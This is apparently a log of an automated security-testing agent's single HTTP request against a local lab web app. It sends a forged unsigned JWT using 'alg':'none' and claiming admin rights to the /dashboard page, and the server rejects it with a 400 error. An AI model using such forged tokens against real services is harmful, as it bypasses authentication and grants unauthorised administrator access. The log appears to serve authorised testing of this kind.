# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: jwt_alg_none_bypass
- **Call ID**: 3KZlf2CWk7QmsjTeU5CV465AdqH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.; session=eyJ1c2VyX2lkIjoxMDAzMn0.asxIlg.9V_U6kCmc2VLuqwr7Uri4AEy-Sc'
https: auto
method: GET
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32810/dashboard
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32810/dashboard)
[info] request packet (375 bytes):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.; session=eyJ1c2VyX2lkIjoxMDAzMn0.asxIlg.9V_U6kCmc2VLuqwr7Uri4AEy-Sc


[info] remote 127.0.0.1:32810 is open
[info] dns: 101ns, connect: 243.987µs, server: 8.503645ms, total: 9.667025ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 43)
[info] response packet [size:297] saved to /home/djx/yakit-projects/temp/http-response-3279558358.txt
[info] response packet (297 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Wed, 09 Dec 2026 02:44:30 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 43

Authentication Token has an invalid UserID.
``````````

## STDERR

(empty)
